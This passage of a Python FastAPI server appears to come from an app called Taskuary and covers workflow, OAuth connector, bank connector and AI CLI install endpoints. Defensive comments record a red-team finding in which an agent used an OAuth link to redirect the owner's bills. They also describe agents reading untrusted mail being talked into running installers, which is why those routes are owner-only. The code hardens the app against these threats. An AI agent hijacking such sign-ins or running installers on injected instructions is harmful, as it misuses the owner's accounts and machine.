    # ...every tile with its sentence: one saved before tiles were sentences is described from its config, and kept on the next Save
    return {'source_id': sid, 'active': bool(src.get('Active')), 'config': dashboards.with_said(dashboards.keyed(cfg)), 'data': data,
            'problems': dashboards.said_on_page(store, sid, cfg, data)}


@app.get('/api/workflows')
def workflows_catalog():
    """Configured workflows and request procedures, read apart (PW-203/207): a job the owner scheduled is not
    a skill, and a skill is not a scheduled job."""
    from . import workflows
    return workflows.catalog(store)

@app.get('/api/workflows/brain')
def workflow_brain():
    """The workflow editor's Model and Effort: the general agents' brain a blank runs on, its models, and only the efforts each takes."""
    from . import workflows
    return workflows.brain_options(store)

@app.post('/api/workflows/compose')
def workflow_compose(body: dict):
    """Describe a stateful invoice or scheduled AI-agent workflow; return an editable draft."""
    from .compose import compose_workflow
    from . import workflows
    out = compose_workflow(store, (body or {}).get('ask') or '', _llm(), (body or {}).get('answers'))
    # ...a coding routine's repository and skill are the owner's picks on New → Routine, laid over the draft as given (workflows.with_runs)
    if out.get('config'): out['config'] = workflows.with_runs(out['config'], (body or {}).get('runs'))
    if out.get('config'):
        store.audit('workflow', 0, 'compose', ACTOR,
                    detail={'ask': ((body or {}).get('ask') or '')[:300],
                            'type': out['config'].get('type'), 'confidence': out.get('confidence')})
    return out

@app.post('/api/workflows/step-test')
def workflow_step_test(body: dict):
    """Run ONE step with the outputs the page already has for the steps above it (n8n's "execute node"): testing step 4 never
    re-runs the writes in steps 1-3. Reads and AI steps run for real, through the same switch and scope checks as a scheduled run;
    a task, a draft, an agent hand-off and a write come back `dry` - what it WOULD do, rendered."""
    from . import flow, workflows
    b = body or {}
    steps, i = b.get('flow') or [], b.get('index')
    if not isinstance(steps, list) or not isinstance(i, int) or not 0 <= i < len(steps): raise HTTPException(422, 'say which step to test')
    src = store.get_source(int(b['source_id'])) if str(b.get('source_id') or '').isdigit() else None
    cfg = {**(workflows.cfg_of(src) if src else {}), 'title': b.get('title') or '', 'inputs': b.get('inputs') or {}, 'flow': steps}
    ctx = flow.context(cfg, 'manual', (src or {}).get('SourceId'))
    outs = b.get('outputs') or {}
    for s in steps[:i]:
        if isinstance(outs.get(s.get('id')), dict): flow._add(ctx, s, {**outs[s['id']], 'id': s['id']})
    step = steps[i]
    llm = _llm() if step.get('kind') == 'ai' else None
    return flow.run_step(store, step, ctx, llm, None, dry=True, title=cfg['title'],
                         src=src or {'ConfigJson': json.dumps(cfg)}, recs=[outs[s['id']] for s in steps[:i] if isinstance(outs.get(s.get('id')), dict)])

@app.post('/api/workflows/{sid}/repair')
def workflow_repair(sid: int, body: dict = None):
    """Fix with AI: one composer round over a failed run's failed step, peeking at the real schema. Returns {flow, explain, diff}
    for the editor to show as an unsaved change - nothing is kept until the owner saves it."""
    from . import flow, workflows
    src = store.get_source(sid)
    if not src: raise HTTPException(404, 'routine not found')
    b = body or {}
    run = store.get_report_run(int(b['run_id'])) if str(b.get('run_id') or '').isdigit() else None
    if not run or run.get('sourceId') != sid: raise HTTPException(404, 'that run is not one of this workflow\'s')
    cfg = workflows.cfg_of(src)
    if isinstance(b.get('flow'), list) and b['flow']: cfg = {**cfg, 'flow': b['flow']}     # the editor's own unsaved list
    out = flow.repair(store, cfg, run, _llm(), sid)
    if out.get('flow'): store.audit('workflow', sid, 'repair_drafted', ACTOR, detail={'run': run['runId'], 'explain': out.get('explain')})
    return out

# ── QuickBooks Online (quickbooks.py): OAuth against Intuit, with a redirect back to this server ──
@app.get('/api/connectors/{cid}/quickbooks/status')
def quickbooks_status(cid: int):
    """What the card needs to draw its Connect box: the redirect URI the Intuit app must carry,
    whether a token is on the card, and which company it is for."""
    from . import quickbooks as qb
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'quickbooks': raise HTTPException(404, 'not a QuickBooks connector')
    conf = json.loads(c.get('ConfigJson') or '{}')
    return {'redirect_uri': qb.redirect_uri(cfg['server']), 'connected': bool(c.get('Secret')),
            'realm_id': conf.get('realm_id') or '', 'env': conf.get('env') or 'production', 'has_app': bool(conf.get('client_id') and conf.get('client_secret'))}

@app.get('/api/connectors/{cid}/quickbooks/authorize')
def quickbooks_authorize(request: Request, cid: int):
    """Where the browser goes to say yes. The state carries the connector id back - and only the owner is handed it: an agent holding one
    signed in to a company of its own choosing through its own browser, and the card posted his bills there (red team F6)."""
    from . import quickbooks as qb
    _owner_only(request, OAUTH_OWNER)
    c = store.get_connector(cid)
    if not c or c['Type'] != 'quickbooks': raise HTTPException(404, 'not a QuickBooks connector')
    nonce = secrets.token_urlsafe(16); _QB_STATES[cid] = (nonce, time.time())
    try: return {'url': qb.authorize_url(json.loads(c.get('ConfigJson') or '{}'), qb.redirect_uri(cfg['server']), f'tq-{cid}-{nonce}')}
    except qb.QuickBooksError as e: raise HTTPException(409, str(e))

_QB_STATES = {}      # connector id -> (nonce, issued at): a callback must answer a Connect we actually started
OAUTH_OWNER = "connecting an account is the owner's own sign-in - an agent is never handed its link (the state in it re-points the card)"

@app.get('/api/quickbooks/callback', response_class=HTMLResponse)
def quickbooks_callback(code: str = None, state: str = '', realmId: str = None, error: str = None):
    """Intuit sends the browser back here with the code and the company id. The exchange happens
    server-side and the refresh token never reaches the page; the tab just says it worked."""
    from . import quickbooks as qb
    # this page is outside the token gate (Intuit redirects to it), and it echoes what the query
    # string said: escaped, and under a CSP, or a crafted link ran script on the origin that holds
    # the API token (audit 2026-09-02)
    from html import escape as _esc
    csp = {'Content-Security-Policy': "default-src 'none'; style-src 'unsafe-inline'"}
    page = lambda msg, ok=True: HTMLResponse(f'<!doctype html><meta charset=utf-8><title>Taskuary</title><body style="font:15px system-ui;padding:40px;color:#262521;background:#f6f4f1">'
                                             f'<p style="font-weight:700">{"Connected" if ok else "Not connected"}</p><p>{_esc(str(msg))}</p><p style="color:#6e685f">You can close this tab and go back to Taskuary.</p>', headers=csp)
    if error: return page(f'Intuit said: {error}', False)
    if not (code and state.startswith('tq-') and realmId): return page('the callback came back without a code or a company id', False)
    try: cid, nonce = int(state.split('-')[1]), state.split('-', 2)[2]
    except (ValueError, IndexError): return page('bad state', False)
    issued = _QB_STATES.pop(cid, None)
    if not issued or issued[0] != nonce or time.time() - issued[1] > 900: return page('this Connect link is not one Taskuary issued in the last 15 minutes - press Connect on the card again', False)
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'quickbooks': return page('no such QuickBooks card', False)
    try:
        conf = qb.connection(store, cid)
        qb.exchange_code(conf, code, qb.redirect_uri(cfg['server']), realmId)
        store.save_connector({'ConnectorId': cid, 'Active': True}, ACTOR)
        store.audit('connector', cid, 'quickbooks_connected', ACTOR, detail={'realm_id': realmId})
    except Exception as e: return page(str(e)[:300], False)
    return page(f'QuickBooks company {realmId} is connected to the {c["Name"]} card. Press Test there to read the company name.')

# Zoho Invoice uses the same local OAuth shape as QuickBooks, but a token can see multiple
# organizations. Connect selects the first one; the organization id remains editable on the card.
_ZOHO_STATES = {}

@app.get('/api/connectors/{cid}/zoho/status')
def zoho_status(cid: int):
    from . import zoho
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'zoho_invoice': raise HTTPException(404, 'not a Zoho Invoice connector')
    conf = json.loads(c.get('ConfigJson') or '{}')
    return {'redirect_uri': zoho.redirect_uri(cfg['server']), 'connected': bool(c.get('Secret')),
            'organization_id': conf.get('organization_id') or '',
            'organization_name': conf.get('organization_name') or '',
            'has_app': bool(conf.get('client_id') and conf.get('client_secret'))}

@app.get('/api/connectors/{cid}/zoho/authorize')
def zoho_authorize(request: Request, cid: int):
    from . import zoho
    _owner_only(request, OAUTH_OWNER)
    c = store.get_connector(cid)
    if not c or c['Type'] != 'zoho_invoice': raise HTTPException(404, 'not a Zoho Invoice connector')
    nonce = secrets.token_urlsafe(16); _ZOHO_STATES[cid] = (nonce, time.time())
    try: return {'url': zoho.authorize_url(json.loads(c.get('ConfigJson') or '{}'), zoho.redirect_uri(cfg['server']), f'tq-{cid}-{nonce}')}
    except zoho.ZohoError as e: raise HTTPException(409, str(e))

@app.get('/api/zoho/callback', response_class=HTMLResponse)
def zoho_callback(code: str = None, state: str = '', error: str = None):
    from . import zoho
    from html import escape as _esc
    csp = {'Content-Security-Policy': "default-src 'none'; style-src 'unsafe-inline'"}
    page = lambda msg, ok=True: HTMLResponse(f'<!doctype html><meta charset=utf-8><title>Taskuary</title><body style="font:15px system-ui;padding:40px;color:#262521;background:#f6f4f1">'
        f'<p style="font-weight:700">{"Connected" if ok else "Not connected"}</p><p>{_esc(str(msg))}</p><p style="color:#6e685f">You can close this tab and go back to Taskuary.</p>', headers=csp)
    if error: return page(f'Zoho said: {error}', False)
    if not (code and state.startswith('tq-')): return page('the callback came back without a code', False)
    try: cid, nonce = int(state.split('-')[1]), state.split('-', 2)[2]
    except (ValueError, IndexError): return page('bad state', False)
    issued = _ZOHO_STATES.pop(cid, None)
    if not issued or issued[0] != nonce or time.time() - issued[1] > 900:
        return page('this Connect link expired; press Connect on the Zoho card again', False)
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'zoho_invoice': return page('no such Zoho Invoice card', False)
    try:
        conf = zoho.connection(store, cid)
        zoho.exchange_code(conf, code, zoho.redirect_uri(cfg['server']))
        orgs = zoho.organizations(conf)
        if not orgs: raise RuntimeError('the account returned no Zoho Invoice organizations')
        first = orgs[0]
        zoho._save(conf, organization_id=str(first.get('organization_id')), organization_name=first.get('name'))
        store.save_connector({'ConnectorId': cid, 'Active': True}, ACTOR)
        store.audit('connector', cid, 'zoho_connected', ACTOR, detail={'organization_id': first.get('organization_id')})
    except Exception as e: return page(str(e)[:300], False)
    return page(f'Zoho Invoice organization {first.get("name") or first.get("organization_id")} is connected. Go back to Taskuary - its card goes on by itself.')

# LinkedIn takes the same local OAuth road as QuickBooks and Zoho. What differs is the end of it:
# there is no company or organization to choose, and the token that arrives IS the card's secret
# rather than a refresh token, because LinkedIn grants refresh tokens only to approved apps.
_LI_STATES = {}

@app.get('/api/connectors/{cid}/linkedin/status')
def linkedin_status(cid: int):
    from . import linkedin
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'linkedin': raise HTTPException(404, 'not a LinkedIn connector')
    conf = json.loads(c.get('ConfigJson') or '{}')
    return {'redirect_uri': linkedin.redirect_uri(cfg['server']), 'connected': bool(c.get('Secret')),
            'has_app': bool(conf.get('client_id') and conf.get('client_secret')),
            'member': conf.get('member_name') or '', 'days_left': linkedin.days_left(conf)}

@app.get('/api/connectors/{cid}/linkedin/authorize')
def linkedin_authorize(request: Request, cid: int):
    from . import linkedin
    _owner_only(request, OAUTH_OWNER)
    c = store.get_connector(cid)
    if not c or c['Type'] != 'linkedin': raise HTTPException(404, 'not a LinkedIn connector')
    nonce = secrets.token_urlsafe(16); _LI_STATES[cid] = (nonce, time.time())
    try: return {'url': linkedin.authorize_url(json.loads(c.get('ConfigJson') or '{}'),
                                               linkedin.redirect_uri(cfg['server']), f'tq-{cid}-{nonce}')}
    except linkedin.LinkedInError as e: raise HTTPException(409, str(e))

@app.get('/api/linkedin/callback', response_class=HTMLResponse)
def linkedin_callback(code: str = None, state: str = '', error: str = None,
                      error_description: str = None):
    from . import linkedin
    from html import escape as _esc
    csp = {'Content-Security-Policy': "default-src 'none'; style-src 'unsafe-inline'"}
    page = lambda msg, ok=True: HTMLResponse(f'<!doctype html><meta charset=utf-8><title>Taskuary</title><body style="font:15px system-ui;padding:40px;color:#262521;background:#f6f4f1">'
        f'<p style="font-weight:700">{"Connected" if ok else "Not connected"}</p><p>{_esc(str(msg))}</p><p style="color:#6e685f">You can close this tab and go back to Taskuary.</p>', headers=csp)
    if error:
        said = error_description or error
        hint = linkedin.missing_product_hint(said)
        return page(f'LinkedIn said: {said}' + (f' -- {hint}' if hint else ''), False)
    if not (code and state.startswith('tq-')): return page('the callback came back without a code', False)
    try: cid, nonce = int(state.split('-')[1]), state.split('-', 2)[2]
    except (ValueError, IndexError): return page('bad state', False)
    issued = _LI_STATES.pop(cid, None)
    if not issued or issued[0] != nonce or time.time() - issued[1] > 900:
        return page('this Connect link expired; press Connect on the LinkedIn card again', False)
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'linkedin': return page('no such LinkedIn card', False)
    try:
        conf = linkedin.connection(store, cid)
        linkedin.exchange_code(conf, code, linkedin.redirect_uri(cfg['server']))
        # name the member on the card straight away: "Connected" over a card that cannot say WHO
        # is connected is the failure mode of every OAuth button
        me = linkedin.whoami(conf)
        linkedin._save(conf, member_name=me.get('name') or '', member_urn=me.get('author') or '')
        store.save_connector({'ConnectorId': cid, 'Active': True}, ACTOR)
        store.audit('connector', cid, 'linkedin_connected', ACTOR, detail={'member': me.get('name') or ''})
        store.touch_connector(cid); _connected_for(store.get_connector(cid))        # ...the old token's refusal is over, and what waited on it runs
    except Exception as e: return page(str(e)[:300], False)
    left = linkedin.days_left(json.loads((store.get_connector(cid) or {}).get('ConfigJson') or '{}'))
    return page(f'{me.get("name") or "Your LinkedIn account"} is connected'
                + (f' - the token lasts {left} more days' if left else '')
                + '. Go back to Taskuary - its card goes on by itself.')

# ── THE ONE OAUTH ROAD (oauth.py): Basecamp, Box, DocuSign, HubSpot, Salesforce, Threads, Webex, Zoom ──
def _oauth_card(cid: int):
    from . import oauth
    c = store.get_connector(cid)
    if not c or not oauth.spec(c['Type']): raise HTTPException(404, 'not a card that signs in with OAuth')
    return c

@app.get('/api/connectors/{cid}/oauth/status')
def oauth_status(cid: int):
    from . import oauth
    _oauth_card(cid)
    return oauth.status(store, cid, cfg['server'])

@app.post('/api/connectors/{cid}/oauth/start')
def oauth_start(request: Request, cid: int):
    """The vendor's consent page for the card. A POST under /api/connectors: an agent is refused it (guard.DENIED), the demo too."""
    from . import oauth
    _owner_only(request, "signing in to a vendor is the owner's own account - only the owner presses Sign in")
    _oauth_card(cid)
    try: return {'url': oauth.start(store, cid, cfg['server'])}
    except oauth.OAuthError as e: raise HTTPException(409, str(e))

@app.get('/api/oauth/callback', response_class=HTMLResponse)
def oauth_callback(request: Request, code: str = None, state: str = '', error: str = None, error_description: str = None):
    """The vendor's return, outside the token gate like every OAuth return: it answers only a state oauth.start issued, once, within 15
    minutes, from this machine (a tunnel's own connector runs here too). The tab is told whether it worked - never a token."""
    from . import oauth
    if not _is_loopback(request.client.host if request.client else ''):
        return _oauth_tab(False, 'This sign-in only finishes on the computer Taskuary runs on.')
    cid = (oauth._FLOWS.get(str(state or '')) or {}).get('cid')
    ok, msg = oauth.finish(store, code or '', state, error or '', error_description or '')
    if ok and cid: store.touch_connector(cid); _connected_for(store.get_connector(cid))       # ...what waited on this sign-in goes on
    return _oauth_tab(ok, msg, head='Signed in' if ok else 'Not signed in')

# ── A VENDOR'S PUSH (pushin.py): LINE's webhook, SendGrid's Inbound Parse - checked, queued, filed by the next sync ──
@app.post('/api/inbound/{kind}/{cid}')
@app.post('/api/inbound/{kind}/{cid}/{key}')
async def inbound_push(request: Request, kind: str, cid: int, key: str = ''):
    from . import pushin
    body, ct = await request.body(), request.headers.get('content-type') or ''
    form = {k: v for k, v in (await request.form()).items() if isinstance(v, str)} if 'form' in ct else None
    try: n = await run_in_threadpool(pushin.take, store, kind, cid, key, dict(request.headers), body, form)
    except pushin.Refused as e: raise HTTPException(403, str(e))
    return {'taken': n}

@app.get('/api/connectors/{cid}/inbound')
def inbound_address(request: Request, cid: int):
    """The path a vendor pushes to - the owner's alone: SendGrid's carries the card's secret."""
    from . import pushin
    _owner_only(request, "where a vendor pushes mail in is the owner's to see")
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] not in pushin.KINDS: raise HTTPException(404, 'not a card a vendor pushes to')
    return {'path': pushin.path(store, c)}

@app.get('/api/connectors/{cid}/guide')
def guide_values(request: Request, cid: int):
    """The values the card's guide names - the redirect its sign-in sends, the push path, the scopes - for its steps to show and copy
    (guidevalues.py). The owner's: a push path carries the card's key."""
    from . import guidevalues
    _owner_only(request, "a card's guide values are the owner's to see")
    c = store.get_connector(cid, with_secret=True)
    if not c: raise HTTPException(404, 'no such connection')
    return {'values': guidevalues.values(store, c, cfg['server'])}

@app.get('/api/connectors/{cid}/zoho/customers')
def zoho_customers(cid: int):
    from . import scopes, zoho
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'zoho_invoice': raise HTTPException(404, 'not a Zoho Invoice connector')
    try:
        scopes.require(c, 'zoho_customers')
        return {'data': zoho.customers(zoho.connection(store, cid))}
    except Exception as e: raise HTTPException(422, str(e)[:500])

# ── Teller (teller.py): the card runs Teller Connect in the browser; the token it hands back lands here ──
class TellerEnrollBody(BaseModel): access_token: str; enrollment_id: str | None = None; institution: str | None = None

@app.get('/api/connectors/{cid}/teller/status')
def teller_status(cid: int):
    from .teller import CONNECT_JS
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'teller': raise HTTPException(404, 'not a Teller connector')
    conf = json.loads(c.get('ConfigJson') or '{}')
    return {'has_app': bool(conf.get('application_id')), 'connected': bool(c.get('Secret')), 'environment': conf.get('environment') or 'sandbox',
            'institution': conf.get('institution') or '', 'application_id': conf.get('application_id') or '', 'connect_js': CONNECT_JS}

@app.post('/api/connectors/{cid}/teller/enroll')
def teller_enroll(cid: int, body: TellerEnrollBody):
    """Teller Connect finished in the owner's browser: keep the access token (write-only) and name the
    bank on the card. The token never shows again; Test proves it works."""
    c = store.get_connector(cid)
    if not c or c['Type'] != 'teller': raise HTTPException(404, 'not a Teller connector')
    if not body.access_token.strip(): raise HTTPException(422, 'no access token in the enrolment')
    store.save_connector({'ConnectorId': cid, 'Secret': body.access_token.strip(), 'Active': True}, ACTOR)
    store.merge_connector_config(cid, {k: v for k, v in (('enrollment_id', body.enrollment_id), ('institution', body.institution)) if v})
    store.audit('connector', cid, 'teller_enrolled', ACTOR, detail={'institution': body.institution or ''})
    return {'ok': True}

# ── SimpleFIN (simplefin.py): the owner pastes a setup token; the server spends it, once ──
class SimpleFinClaimBody(BaseModel): setup_token: str

@app.get('/api/connectors/{cid}/simplefin/status')
def simplefin_status(cid: int):
    """Nothing has to be saved before connecting - there is no application to register and no
    certificate, so `has_app` is true from the start. `connected` is whether the access URL is on
    the card."""
    from .simplefin import BRIDGE, budget
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'simplefin': raise HTTPException(404, 'not a SimpleFIN connector')
    conf = json.loads(c.get('ConfigJson') or '{}')
    return {'has_app': True, 'connected': bool(c.get('Secret')), 'bridge': BRIDGE,
            'institution': conf.get('institution') or '', 'reads_today': budget()}

@app.post('/api/connectors/{cid}/simplefin/claim')
def simplefin_claim(cid: int, body: SimpleFinClaimBody):
    """Trade the setup token for the access URL and keep only the URL (write-only).

    The token is SPENT by this call - SimpleFIN answers a second claim with "Forbidden" - so the
    422s below matter: a mistyped token must fail before it is thrown away, and a token that was
    already claimed must say so in those words rather than looking like a network fault. The
    access URL carries its own basic-auth credentials, which is why it never comes back out."""
    from .simplefin import SimpleFinError, claim, claim_url
    c = store.get_connector(cid)
    if not c or c['Type'] != 'simplefin': raise HTTPException(404, 'not a SimpleFIN connector')
    try: claim_url(body.setup_token)                       # decodes, or 422 with the reason
    except ValueError as e: raise HTTPException(422, str(e)) from e
    try: access = claim(body.setup_token)
    except SimpleFinError as e: raise HTTPException(422, str(e)) from e
    store.save_connector({'ConnectorId': cid, 'Secret': access, 'Active': True}, ACTOR)
    store.audit('connector', cid, 'simplefin_claimed', ACTOR, detail={'host': access.split('@')[-1].split('/')[0]})
    return {'ok': True}

@app.get('/api/intacct/fields')
def intacct_object_fields(obj: str, connector_id: int = None):
    """What this company's copy of an Intacct object actually carries, custom fields and all.

    "I don't know what fields off hand Intacct has set up" is not a question anybody should answer
    from memory - Sage knows, the lookup call is cheap, and a hardcoded field list is wrong the day
    somebody adds a field. The source card asks this and the owner clicks the ones they want."""
    from .intacct import fields_of
    from .reports import intacct_connection
    try: return {'ok': True, 'data': fields_of(intacct_connection(store, connector_id), (obj or '').strip())}
    except Exception as e: return {'ok': False, 'error': str(e)[:500]}

@app.post('/api/reports/compose-sources')
def report_compose_sources(body: dict):
    """Say what a check should READ; get the source cards back. The step below /compose: no title,
    no schedule, just the part of the form that needs knowing an object name or a field id.

    This is what the Assistant's Pipeline step calls - and what a single source card calls with its
    own type in `type`, so "AP bills due in the next 30 days" comes back as the object, the fields
    this company's Intacct actually has, and the filter."""
    from .compose import compose_sources
    b = body or {}
    out = compose_sources(store, b.get('ask') or '', _llm(), (b.get('type') or '').strip() or None, b.get('answers'))
    if out.get('sources'):
        store.audit('report', 0, 'compose_sources', ACTOR,
                    detail={'ask': (b.get('ask') or '')[:300], 'confidence': out.get('confidence'),
                            'types': [s.get('type') for s in out['sources']]})
    return out

@app.post('/api/reports/preview')
def report_preview(body: dict):
    """Dry-run a report config - executor plus the AI pass when ai_prompt is set -
    without filing a row. Exactly what a scheduled run would produce."""
    # ...including the write, when the executor IS a write (intacct_create posts the bill): the
    # card's switch and its scope apply to a dry run exactly as to a scheduled one (audit 2026-09-02)
    from .reports import card_of
    from . import scopes
    t = (body or {}).get('type')
    if t == 'zoho_monthly_invoices':
        selected = len((body or {}).get('customers') or [])
        return {'ok': bool(selected), 'headline': f'{selected} customer invoice(s) per monthly batch',
                'summary': ('The schedule opens an editable batch. Prepare creates Zoho drafts; each email waits on the task. Nothing sends automatically.'
                            if selected else 'Choose at least one Zoho customer.'), 'rows': selected, 'chart': ''}
    conn = store.get_connector_by_type(card_of(t)) if t in REGISTRY and card_of(t) else None
    if conn:
        if not conn.get('Active'): return {'ok': False, 'error': f'the {card_of(t)} connection is off - turn it on under Connections'}
        try: scopes.require(conn, t)
        except PermissionError as e: return {'ok': False, 'error': str(e)[:500]}
    try:
        head, summary = render_report(store, body, _llm() if body.get('ai_prompt') else None)
        # the chart is half of what a scheduled run hands back, so the dry run has to show it -
        # rendered in memory here, since a preview files no message to hang an attachment on
        from .artifacts import chart_asked, rows_from_body, strip_directive, to_svg_chart
        svg, rows = '', rows_from_body(summary)
        if rows and (want := chart_asked(store, summary)):
            val, lab, ctitle = want
            svg = to_svg_chart(rows, None, ctitle or body.get('title') or head, val, lab) or ''
        return {'ok': True, 'headline': head, 'summary': strip_directive(summary)[:4000],
                'rows': len(rows), 'chart': svg}
    except Exception as e:
        return {'ok': False, 'error': str(e)[:500]}

class SetupBody(BaseModel): dismissed: bool

@app.get('/api/cli/detect')
def cli_detect():
    """The AI CLIs on this machine. Most people already pay for one and have no separate API key,
    so the wizard offers what they have before it asks for a key."""
    from . import clis
    return {'data': clis.detect(store), 'tools': clis.tools()}    # tools: optional helpers (agent-browser), never offered as agents

class CliInstallBody(BaseModel):
    name: str
    terminal: bool = False
    connecting: bool = False      # Connect's own step: updated only where it is behind, its line said either way (cliinstall.bring_current)

@app.post('/api/cli/install')
@app.post('/api/cli/install/terminal')
def cli_install(body: CliInstallBody):
    """Install a coding CLI on this machine. The owner's button - it is on guard.DENIED, because
    an agent that can run a vendor installer can be talked into running any installer.

    Returns immediately with the phase: an npm -g of a whole CLI is a minute on a slow line, and
    the browser polls /api/cli/install/state rather than holding a request open for it."""
    from . import cliinstall
    name = str(body.name or '')
    if name not in cliinstall.RECIPES:
        raise HTTPException(422, f'{name} is not one of the CLIs Taskuary installs '
                                 f'({", ".join(sorted(cliinstall.RECIPES))})')
    # one at a time, and say WHOSE - the phase is global, so a second press would otherwise poll
    # the first install's state and report its success as its own
    now = cliinstall.state()
    if now['phase'] == 'installing' and now['name'] != name:
        raise HTTPException(409, f'{now["name"]} is installing right now - one at a time')
    if body.terminal:
        from . import cli_install_terminal
        try: out = cli_install_terminal.start(store, name, actor=ACTOR)
        except (ValueError, RuntimeError, OSError) as e: raise HTTPException(422, str(e))
    else: out = cliinstall.start(name)
    store.audit('connector', 0, 'cli_install_started', ACTOR, detail={'name': name})
    return out

@app.post('/api/cli/update')
@app.post('/api/cli/update/terminal')
def cli_update(body: CliInstallBody):
    """Bring an already-installed CLI up to date, from the AI CLI agents page.

    A CLI too old for the model its own config pins fails every run and says so only in the JSON
    it writes to stdout - codex 0.148.0 answering "requires a newer version of Codex" to everything
    Taskuary asked it (the owner, 2026-09-11). On guard.DENIED beside /api/cli/install, and it
    reports through the same phase the install does: the page polls, it does not hold a request.
    """
    from . import cliinstall
    name = str(body.name or '')
    if name not in (cliinstall.RECIPES if body.connecting else cliinstall.UPDATES):
        raise HTTPException(422, f'Taskuary has no updater for {name} '
                                 f'({", ".join(sorted(cliinstall.UPDATES))})')
    now = cliinstall.state()
    if now['phase'] == 'installing' and now['name'] != name:
        raise HTTPException(409, f'{now["name"]} is {now.get("verb") or "install"}ing right now - one at a time')
    if body.terminal:
        from . import cli_install_terminal
        try: out = cli_install_terminal.start(store, name, verb='update', actor=ACTOR)
        except (ValueError, RuntimeError, OSError) as e: raise HTTPException(422, str(e))
    else: out = cliinstall.start_update(name, connecting=body.connecting)
    store.audit('connector', 0, 'cli_update_started', ACTOR, detail={'name': name})
    return out

@app.post('/api/cli/connector')
@app.post('/api/cli/connector/terminal')
def cli_connector(body: CliInstallBody):
    """Install or update a CLI's agent connector alone (acpadapter) - the card's "Faster agent start" line. The CLI's own install
    takes this step already; this is for a CLI that was here first. On guard.DENIED beside /api/cli/install, on the same phase."""
    from . import acpadapter, cliinstall
    name = str(body.name or '')
    if not acpadapter.row(name): raise HTTPException(422, f'{name} needs no agent connector')
    now = cliinstall.state()
    if now['phase'] == 'installing' and now['name'] != name:
        raise HTTPException(409, f'{now["name"]} is {now.get("verb") or "install"}ing right now - one at a time')
    if body.terminal:
        from . import cli_install_terminal
        try: out = cli_install_terminal.start(store, name, verb='connector', actor=ACTOR)
        except (ValueError, RuntimeError, OSError) as e: raise HTTPException(422, str(e))
    else: out = cliinstall.start_connector(name)
    store.audit('connector', 0, 'cli_connector_started', ACTOR, detail={'name': name})
    return out

@app.get('/api/cli/install/state')
def cli_install_state():
    """Which phase the install is in, and the absolute path once there is one. The page saves
    THAT as the agent's cmd - a GUI app keeps the PATH it was launched with, so a profile that
    depends on PATH is a profile that works tomorrow instead of now."""
    from . import cliinstall
    return cliinstall.state()

class CliSetupBody(BaseModel): name: str; login: bool = False

@app.post('/api/cli/setup')
def cli_setup(body: CliSetupBody):
    """Open the CLI itself in a live pane, as a setup task on the Board, and let it run its own
    onboarding - settings, then the sign-in.

    On guard.DENIED beside /api/cli/install: an agent reads untrusted mail, and an agent that can
    run a CLI's setup on this machine can be talked into running one. A second press reattaches to
    the open pane rather than starting a second one beside it."""
    from . import clis, clisetup
    name = str(body.name or '')
    label = next((k['label'] for k in clis.KNOWN if k['name'] == name), '')
    try: return clisetup.start(store, name, ACTOR, label=label, login=body.login)
    # ...and every other way a PANE can fail to open is an answer too, not a crash: no pywinpty on
    # this Windows, a shim the ConPTY cannot spawn, a folder that is gone. The owner pressed Test,
    # watched it pass, pressed Set it up and got a bare 500 (2026-09-22). What stopped it is the
    # thing they need to read.
    except (ValueError, RuntimeError, OSError) as e:
        raise HTTPException(422, f'{name} could not be opened in a live pane - {e}')

def _signin_of(sid: str):
    from . import terminal as term
    t = term.SESSIONS.get(sid); s = getattr(t, 'signin', None)
    if not s: raise HTTPException(404, 'no set-up is open there')
    return s

@app.get('/api/cli/setup/{sid}/signin')
def cli_setup_signin(sid: str, request: Request):
    "A set-up pane's sign-in as its card shows it (clisetup.Signin): the link opened in his browser, a code to show or one it waits on."
    _owner_only(request, "a sign-in is the owner's")
    return _signin_of(sid).state()

@app.get('/api/cli/setup/{sid}/progress')
def cli_setup_progress(sid: str, request: Request):
    _owner_only(request, "a sign-in is the owner's")
    return _signin_of(sid).progress()


@app.post('/api/cli/setup/{sid}/verify')
def cli_setup_verify(sid: str, request: Request):
    from . import clisetup
    _owner_only(request, "a sign-in is the owner's")
    signin = _signin_of(sid)
    try:
        if ok := signin.verify(): clisetup.keep_account(store, signin.t.setup)
        return {'ok': ok}
    except Exception:
        # Never echo CLI output, sign-in codes, command lines or credentials into a setup card.
        return {'ok': False}


@app.post('/api/cli/setup/{sid}/reopen')
def cli_setup_reopen(sid: str, request: Request):
    _owner_only(request, "a sign-in is the owner's")
    try: _signin_of(sid).reopen()
    except ValueError as e: raise HTTPException(409, str(e))
    return {'ok': True}


class CliCodeBody(BaseModel): code: str

@app.post('/api/cli/setup/{sid}/code')
def cli_setup_code(sid: str, body: CliCodeBody):
    "His code from the sign-in page, typed into the CLI's prompt with Enter. On guard.DENIED under /api/cli/setup."
    s = _signin_of(sid)
    try: s.give(body.code)
    except ValueError as e: raise HTTPException(422, str(e))
    return s.state()

@app.get('/api/cli/wall')
def cli_wall():
    "The AI CLI agents card's one line about the OS wall around agents, and its press (sandboxsetup.card)."
    from . import sandboxsetup
    return sandboxsetup.card()

@app.post('/api/cli/setup/wall')
def cli_setup_wall():
    """His Set up for the wall (sandboxsetup.set_up): on Windows the one admin prompt. On guard.DENIED under /api/cli/setup."""
    from . import sandboxsetup
    out = sandboxsetup.set_up(store)
    store.audit('setting', 0, 'sandbox_set_up', ACTOR, detail={'walled': out['walled'], 'error': out.get('error', '')})
    return out

@app.get('/api/setup')
def setup_state():
    """What still stands between this install and a working funnel, read off real state - so a
    step un-does itself if the connection behind it is removed. The ONE setup state (firstrun.state, what /api/setup/first-run
    answers) with the walk's checklist on it: the top bar's chip reads its `left` and `todo`, the canvas the rest."""
    from . import setup as setup_mod
    return setup_mod.page(store)

@app.post('/api/setup/dismiss')
def setup_dismiss(body: SetupBody):
    """"I know, leave me alone." A setting, so it stays dismissed across restarts - and it is
    reversible, because a checklist you cannot get back is a worse trap than one you cannot hide."""
    from . import setup as setup_mod, firstrun
